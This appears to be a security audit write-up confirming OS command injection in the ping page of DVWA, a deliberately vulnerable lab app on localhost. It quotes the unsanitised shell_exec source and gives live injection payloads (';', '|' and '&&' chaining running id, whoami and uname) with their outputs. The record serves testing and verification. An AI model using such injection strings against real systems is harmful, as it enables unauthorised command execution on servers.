# H2 Independent Audit — Command Injection (vulnerabilities/exec/)

**Hypothesis:** The ping utility at vulnerabilities/exec/ passes the ip parameter directly to shell_exec without sanitization, enabling OS command injection.

**Auditor method:** Independent reproduction (no verifier evidence consulted). Designed own payloads, authenticated to DVWA, POSTed to live endpoint.

## Setup

1. GET `http://localhost:4280/login.php` — extract `user_token`
2. POST login: `username=admin&password=password&Login=Login&user_token=...`
3. Session cookies: `PHPSESSID=...`, `security=low`
4. Target: POST `http://localhost:4280/vulnerabilities/exec/` with form fields `ip` and `Submit`

## Source review (independent, targets/dvwa)

`targets/dvwa/vulnerabilities/exec/source/low.php`:

```php
$target = $_REQUEST[ 'ip' ];
// ...
$cmd = shell_exec( 'ping  -c 4 ' . $target );
$html .= "<pre>{$cmd}</pre>";
```

User-controlled `ip` is concatenated into a shell command with no escaping or filtering.

## Live tests

### Test 1 — semicolon chaining (primary success criterion)

**Request:**
```
POST /vulnerabilities/exec/
ip=127.0.0.1; echo AUDIT_MARK_H2; id
Submit=Submit
```

**Observed response (pre block):**
```
PING 127.0.0.1 (127.0.0.1): 56 data bytes
...
AUDIT_MARK_H2
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

**Criterion met:** Unique marker `AUDIT_MARK_H2` and `id` output appear in the page — injected shell commands executed as www-data.

### Test 2 — pipe

**Request:** `ip=127.0.0.1|whoami`

**Observed:**
```
www-data
```

### Test 3 — logical AND

**Request:** `ip=127.0.0.1 && uname -a`

**Observed (after ping output):**
```
Linux 14cd01366aa9 6.12.76-linuxkit #1 SMP Tue Jul 21 14:38:37 UTC 2026 x86_64 GNU/Linux
```

## Verdict

**audited-confirmed.** Command injection is real and independently reproducible at security=low. Multiple shell metacharacters (`;`, `|`, `&&`) allow arbitrary command execution via the `ip` parameter, matching the unsanitized `shell_exec` concatenation in low.php.

